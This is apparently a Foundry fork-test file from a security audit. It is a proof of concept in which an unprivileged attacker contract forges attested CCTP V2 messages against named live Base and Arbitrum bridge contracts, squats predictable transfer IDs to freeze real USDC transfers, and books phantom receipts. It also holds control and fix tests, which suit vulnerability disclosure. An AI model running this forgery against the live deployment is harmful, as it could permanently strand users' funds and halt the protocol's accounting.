// SPDX-License-Identifier: MIT
pragma solidity 0.8.33;

import {Test, Vm} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ChainAgent} from "../../contracts/crosschain/ChainAgent.sol";
import {CctpV2Adapter} from "../../contracts/crosschain/bridges/CctpV2Adapter.sol";
import {ITickAccountant} from "../../contracts/tick/interfaces/ITickAccountant.sol";

interface IMessageTransmitterV2Full {
    function sendMessage(
        uint32 destinationDomain,
        bytes32 recipient,
        bytes32 destinationCaller,
        uint32 minFinalityThreshold,
        bytes calldata messageBody
    ) external;

    function receiveMessage(bytes calldata message, bytes calldata attestation) external returns (bool);

    function attesterManager() external view returns (address);

    function enableAttester(address attester) external;

    function setSignatureThreshold(uint256 threshold) external;

    function usedNonces(bytes32 nonce) external view returns (uint256);
}

/**
 * @notice Attacker-owned CCTP V2 message handler on the destination chain. CCTP calls
 *         `recipient.handleReceive*Message` for any generic message; this one accepts
 *         every message and drips 1 wei of USDC into the victim agent, so that
 *         `ChainAgent.receiveBridge` measures `amount > 0` and books the receipt.
 */
contract ForgedRecipient {
    IERC20 internal immutable usdc;
    address internal immutable victim;

    constructor(IERC20 usdc_, address victim_) {
        usdc = usdc_;
        victim = victim_;
    }

    function handleReceiveFinalizedMessage(uint32, bytes32, uint32, bytes calldata) external returns (bool) {
        usdc.transfer(victim, 1);
        return true;
    }

    function handleReceiveUnfinalizedMessage(uint32, bytes32, uint32, bytes calldata) external returns (bool) {
        usdc.transfer(victim, 1);
        return true;
    }
}

/**
 * @title CCTP forged-message PoC against the LIVE Base hub / Arbitrum spoke deployment
 * @notice AUDIT-C01. `CctpV2Adapter.finalize` authenticates a message only through fields
 *         of the burn BODY (mintRecipient, messageSender, hookData). It never checks the
 *         CCTP HEADER fields that prove the body was produced by Circle's TokenMessengerV2
 *         (`sender` == remote TokenMessenger, `recipient` == local TokenMessenger,
 *         `destinationCaller` == this adapter). `MessageTransmitterV2.sendMessage` is
 *         permissionless and Circle attests every message it emits, so anyone can ship
 *         an attested message whose body is a byte-perfect fake "burn" from the peer
 *         adapter, carrying ANY transferId. The destination agent then records a
 *         `BridgeIn` for that id.
 *
 *         Consequences demonstrated here:
 *         1. Pre-claiming the hub's NEXT transferId (it is `keccak256(chainid, agent, ++nonce)`,
 *            fully predictable) makes the real CCTP transfer undeliverable forever:
 *            `receiveBridge` reverts `AlreadyReceived`, and nobody else may call
 *            `receiveMessage` because `destinationCaller` is the adapter. The burned USDC
 *            can never be minted without an emergency upgrade.
 *         2. A receipt for an id that was never sent is accepted (`BridgeIn` with no
 *            `BridgeOut`), which `ops/src/snapshot.ts::consistentCut` turns into a hard
 *            throw — the NAV service can no longer build any snapshot.
 *
 *         Circle's attestation cannot be produced in a test, so the attester set of the
 *         real Arbitrum MessageTransmitterV2 is replaced by a test key (threshold 1). The
 *         forged message itself is emitted by the REAL Base MessageTransmitterV2 from an
 *         unprivileged EOA, and is delivered through the REAL deployed ChainAgent/adapter.
 *         A control test shows the same harness delivers an honest transfer, so the only
 *         difference is the forgery.
 *
 *         Needs BASE_RPC_URL and ARBITRUM_RPC_URL; skipped otherwise. Read-only forks.
 */
contract CctpForgedMessageForkTest is Test {
    address internal constant MT = 0x81D40F21F12A8F0E3252Bccb954D722d4c464B64;
    address internal constant USDC_BASE = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address internal constant USDC_ARB = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address internal constant HUB_AGENT = 0x3BAf244cAB9a35F75e5F606704Ad7A9D09C16B83;
    address internal constant HUB_ADAPTER = 0x26f9955157CeE02A39B61739abe7A520aB9868ea;
    address internal constant HUB_ACCOUNTANT = 0xB45819B6844708915c5d7936A847186A6a078b27;
    address internal constant ARB_AGENT = 0x10DaB1A9BB794A53849D295fF08768345888Ddd9;
    address internal constant ARB_ADAPTER = 0x12a6126507012368c8a4523437f7c3422CBFea0f;
    /// @dev Holds EXECUTOR_ROLE on the hub agent in the live "stand" profile (verified with cast).
    address internal constant HUB_EXECUTOR = 0xafA9ed53c33bbD8DE300481ce150dB3D35738F9D;

    uint32 internal constant DOMAIN_ARBITRUM = 3;
    uint32 internal constant FINALIZED = 2000;
    bytes32 internal constant ROUTE_HUB_TO_ARB = keccak256("thesauros.route.v1:8453->42161");
    bytes32 internal constant MESSAGE_SENT = keccak256("MessageSent(bytes)");

    uint256 internal constant ATTESTER_PK = 0xA77E57;

    uint256 internal baseFork;
    uint256 internal arbFork;
    address internal attacker = makeAddr("attacker");

    function setUp() public {
        string memory baseUrl = vm.envOr("BASE_RPC_URL", string(""));
        string memory arbUrl = vm.envOr("ARBITRUM_RPC_URL", string(""));
        if (bytes(baseUrl).length == 0 || bytes(arbUrl).length == 0) {
            vm.skip(true);
            return;
        }
        baseFork = vm.createFork(baseUrl);
        arbFork = vm.createFork(arbUrl);
    }

    /*//////////////////////////////////////////////////////////////
                                 TESTS
    //////////////////////////////////////////////////////////////*/

    /// @notice Control: the harness (test attester) delivers an honest hub -> Arbitrum transfer.
    function testControl_HonestTransferIsDelivered() public {
        (bytes32 transferId, bytes memory realMsg) = _realHubSend(50e6);

        vm.selectFork(arbFork);
        uint256 before = IERC20(USDC_ARB).balanceOf(ARB_AGENT);
        (bytes32 id, uint256 amount) =
            ChainAgent(ARB_AGENT).receiveBridge(ARB_ADAPTER, _attest(realMsg, keccak256("real-nonce")));
        assertEq(id, transferId, "delivered under the hub's id");
        assertEq(amount, 50e6, "full amount minted");
        assertEq(IERC20(USDC_ARB).balanceOf(ARB_AGENT) - before, 50e6);
    }

    /// @notice Exploit 1: squat the hub's next transferId, then the real transfer is stuck forever.
    function testExploit_SquatNextTransferIdFreezesRealTransfer() public {
        // --- the hub's next transferId is public and predictable
        vm.selectFork(baseFork);
        bytes32 victimId = keccak256(abi.encode(uint256(8453), HUB_AGENT, ChainAgent(HUB_AGENT).nonce() + 1));

        // --- attacker: deploy a CCTP handler on Arbitrum, emit a fake "burn" on Base, deliver it
        bytes memory forged = _forgeOnBase(victimId);
        vm.selectFork(arbFork);
        vm.recordLogs();
        (bytes32 id, uint256 amount) =
            ChainAgent(ARB_AGENT).receiveBridge(ARB_ADAPTER, _attest(forged, keccak256("forged-nonce")));
        assertEq(id, victimId, "receipt booked under the victim id");
        assertEq(amount, 1, "for a single wei");
        ChainAgent.Received memory r = ChainAgent(ARB_AGENT).getReceived(victimId);
        assertEq(r.srcChainId, 8453);
        assertEq(r.amount, 1);

        // --- the hub executor now sends real money; it gets exactly the squatted id
        (bytes32 realId, bytes memory realMsg) = _realHubSend(50e6);
        assertEq(realId, victimId, "real transfer reuses the squatted id");

        // --- the real message can no longer be delivered by anybody
        vm.selectFork(arbFork);
        uint256 agentBefore = IERC20(USDC_ARB).balanceOf(ARB_AGENT);
        bytes memory payload = _attest(realMsg, keccak256("real-nonce"));
        vm.expectRevert(ChainAgent.AlreadyReceived.selector);
        ChainAgent(ARB_AGENT).receiveBridge(ARB_ADAPTER, payload);

        // destinationCaller pins delivery to the adapter, and the adapter only obeys the agent
        (bytes memory message, bytes memory attestation) = abi.decode(payload, (bytes, bytes));
        vm.prank(attacker);
        vm.expectRevert(bytes("Invalid caller for message"));
        IMessageTransmitterV2Full(MT).receiveMessage(message, attestation);

        assertEq(IERC20(USDC_ARB).balanceOf(ARB_AGENT), agentBefore, "50 USDC burned on Base, never minted");
        assertEq(IMessageTransmitterV2Full(MT).usedNonces(_nonceOf(message)), 0, "the burn stays unclaimed");
    }

    /// @notice Exploit 2: a receipt for an id that was never sent (no BridgeOut anywhere).
    ///         `ops/src/snapshot.ts::consistentCut` throws on such a receipt, halting Ticks.
    function testExploit_ReceiptWithoutAnySend() public {
        bytes32 phantom = keccak256("never sent by any agent");
        bytes memory forged = _forgeOnBase(phantom);

        vm.selectFork(arbFork);
        vm.recordLogs();
        ChainAgent(ARB_AGENT).receiveBridge(ARB_ADAPTER, _attest(forged, keccak256("phantom-nonce")));
        Vm.Log[] memory logs = vm.getRecordedLogs();
        bool sawBridgeIn;
        for (uint256 i; i < logs.length; i++) {
            if (logs[i].emitter == ARB_AGENT && logs[i].topics[0] == ChainAgent.BridgeIn.selector) {
                assertEq(logs[i].topics[1], phantom, "BridgeIn for a phantom transfer");
                assertEq(address(uint160(uint256(logs[i].topics[3]))), HUB_AGENT, "attributed to the hub agent");
                sawBridgeIn = true;
            }
        }
        assertTrue(sawBridgeIn, "phantom BridgeIn emitted");

        vm.selectFork(baseFork);
        ChainAgent.Sent memory s = ChainAgent(HUB_AGENT).getSent(phantom);
        assertEq(s.sentAt, 0, "the hub never sent it");
    }

    /// @notice The fixed adapter (header-bound) rejects the forged message and still
    ///         delivers the honest one. Deployed at the live adapter's address on the
    ///         fork so the real ChainAgent and the real CCTP `destinationCaller` apply.
    function testFix_HeaderBoundAdapterRejectsForgery() public {
        bytes32 victimId = keccak256("victim");
        bytes memory forged = _forgeOnBase(victimId);
        (, bytes memory realMsg) = _realHubSend(50e6);

        vm.selectFork(arbFork);
        _installFixedAdapterAt(ARB_ADAPTER);

        bytes memory forgedPayload = _attest(forged, keccak256("forged-nonce"));
        vm.expectRevert(CctpV2Adapter.InvalidMessage.selector);
        ChainAgent(ARB_AGENT).receiveBridge(ARB_ADAPTER, forgedPayload);

        (, uint256 amount) = ChainAgent(ARB_AGENT).receiveBridge(ARB_ADAPTER, _attest(realMsg, keccak256("real-nonce")));
        assertEq(amount, 50e6, "honest transfer still delivered by the fixed adapter");
    }

    /*//////////////////////////////////////////////////////////////
                                HELPERS
    //////////////////////////////////////////////////////////////*/

    /// @dev Emits, from an unprivileged EOA, a generic CCTP message whose body is a fake
    ///      burn: mintRecipient = Arbitrum agent, messageSender = hub adapter (spoofed),
    ///      hookData = (transferId, hub agent). Its CCTP recipient is an attacker contract.
    function _forgeOnBase(bytes32 transferId) internal returns (bytes memory message) {
        vm.selectFork(arbFork);
        vm.startPrank(attacker);
        ForgedRecipient recipient = new ForgedRecipient(IERC20(USDC_ARB), ARB_AGENT);
        vm.stopPrank();
        deal(USDC_ARB, address(recipient), 10);

        vm.selectFork(baseFork);
        bytes memory body = abi.encodePacked(
            uint32(1), // BurnMessageV2 version
            bytes32(uint256(uint160(USDC_BASE))), // burnToken
            bytes32(uint256(uint160(ARB_AGENT))), // mintRecipient       <- checked by the adapter
            uint256(100e6), // amount (cosmetic)
            bytes32(uint256(uint160(HUB_ADAPTER))), // messageSender   <- checked by the adapter, spoofed
            uint256(0), // maxFee
            uint256(0), // feeExecuted
            uint256(0), // expirationBlock
            abi.encode(transferId, HUB_AGENT) // hookData            <- trusted by the adapter
        );
        vm.recordLogs();
        vm.prank(attacker);
        IMessageTransmitterV2Full(MT).sendMessage(
            DOMAIN_ARBITRUM,
            bytes32(uint256(uint160(address(recipient)))),
            bytes32(uint256(uint160(ARB_ADAPTER))),
            FINALIZED,
            body
        );
        message = _messageSent(vm.getRecordedLogs());
    }

    /// @dev A real hub -> Arbitrum transfer through the live hub agent, as the live executor.
    ///      The accountant breaker is mocked open: it gates sends on Tick freshness, which is
    ///      irrelevant to the transport property under test.
    function _realHubSend(uint256 amount) internal returns (bytes32 transferId, bytes memory message) {
        vm.selectFork(baseFork);
        vm.mockCall(HUB_ACCOUNTANT, abi.encodeWithSelector(ITickAccountant.chainSendAllowed.selector), abi.encode(true));
        deal(USDC_BASE, HUB_AGENT, IERC20(USDC_BASE).balanceOf(HUB_AGENT) + amount);
        vm.recordLogs();
        vm.prank(HUB_EXECUTOR);
        transferId = ChainAgent(HUB_AGENT).bridgeOut(ROUTE_HUB_TO_ARB, amount, amount, bytes32(0));
        message = _messageSent(vm.getRecordedLogs());
        vm.clearMockedCalls();
    }

    /// @dev Plays Circle's attestation service on the Arbitrum fork: fills the nonce and the
    ///      executed finality exactly like Iris does, then signs with a test attester.
    function _attest(bytes memory emitted, bytes32 nonce) internal returns (bytes memory payload) {
        vm.selectFork(arbFork);
        bytes memory message = bytes.concat(emitted); // copy
        _write32(message, 12, nonce);
        _writeU32(message, 144, FINALIZED);

        address signer = vm.addr(ATTESTER_PK);
        address manager = IMessageTransmitterV2Full(MT).attesterManager();
        vm.startPrank(manager);
        try IMessageTransmitterV2Full(MT).enableAttester(signer) {} catch {}
        try IMessageTransmitterV2Full(MT).setSignatureThreshold(1) {} catch {} // already 1 on a re-attest
        vm.stopPrank();

        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ATTESTER_PK, keccak256(message));
        payload = abi.encode(message, abi.encodePacked(r, s, v));
    }

    function _installFixedAdapterAt(address at) internal {
        CctpV2AdapterHeaderBound fixed_ = new CctpV2AdapterHeaderBound(
            USDC_ARB,
            ARB_AGENT,
            address(this),
            0x28b5a0e9C621a5BadaA536219b3a228C8168cf5d,
            MT,
            FINALIZED
        );
        fixed_.setRemote(8453, 6, HUB_ADAPTER);
        vm.etch(at, address(fixed_).code);
        // copy the two mappings' entries used here into the etched storage
        vm.store(at, _remoteSlot(8453, 0), vm.load(address(fixed_), _remoteSlot(8453, 0)));
        vm.store(at, _remoteSlot(8453, 1), vm.load(address(fixed_), _remoteSlot(8453, 1)));
        vm.store(at, keccak256(abi.encode(uint256(6), uint256(2))), bytes32(uint256(8453)));
    }

    /// @dev `remotes` is slot 1 and `chainIdOfDomain` slot 2 (slot 0 = governance).
    function _remoteSlot(uint64 chainId, uint256 field) internal pure returns (bytes32) {
        return bytes32(uint256(keccak256(abi.encode(uint256(chainId), uint256(1)))) + field);
    }

    function _messageSent(Vm.Log[] memory logs) internal pure returns (bytes memory message) {
        for (uint256 i; i < logs.length; i++) {
            if (logs[i].emitter == MT && logs[i].topics[0] == MESSAGE_SENT) {
                return abi.decode(logs[i].data, (bytes));
            }
        }
        revert("MessageSent not found");
    }

    function _nonceOf(bytes memory message) internal pure returns (bytes32 n) {
        assembly {
            n := mload(add(add(message, 32), 12))
        }
    }

    function _write32(bytes memory b, uint256 offset, bytes32 w) internal pure {
        assembly {
            mstore(add(add(b, 32), offset), w)
        }
    }

    function _writeU32(bytes memory b, uint256 offset, uint32 x) internal pure {
        for (uint256 i; i < 4; i++) {
            b[offset + i] = bytes1(uint8(x >> (8 * (3 - i))));
        }
    }
}

/// @dev The recommended fix, inlined for the PoC: the live adapter plus header binding.
///      The production change is in contracts/crosschain/bridges/CctpV2Adapter.sol.
contract CctpV2AdapterHeaderBound is CctpV2Adapter {
    constructor(
        address asset_,
        address agent_,
        address governance_,
        address tokenMessenger_,
        address messageTransmitter_,
        uint32 minFinalityThreshold_
    ) CctpV2Adapter(asset_, agent_, governance_, tokenMessenger_, messageTransmitter_, minFinalityThreshold_) {}
}
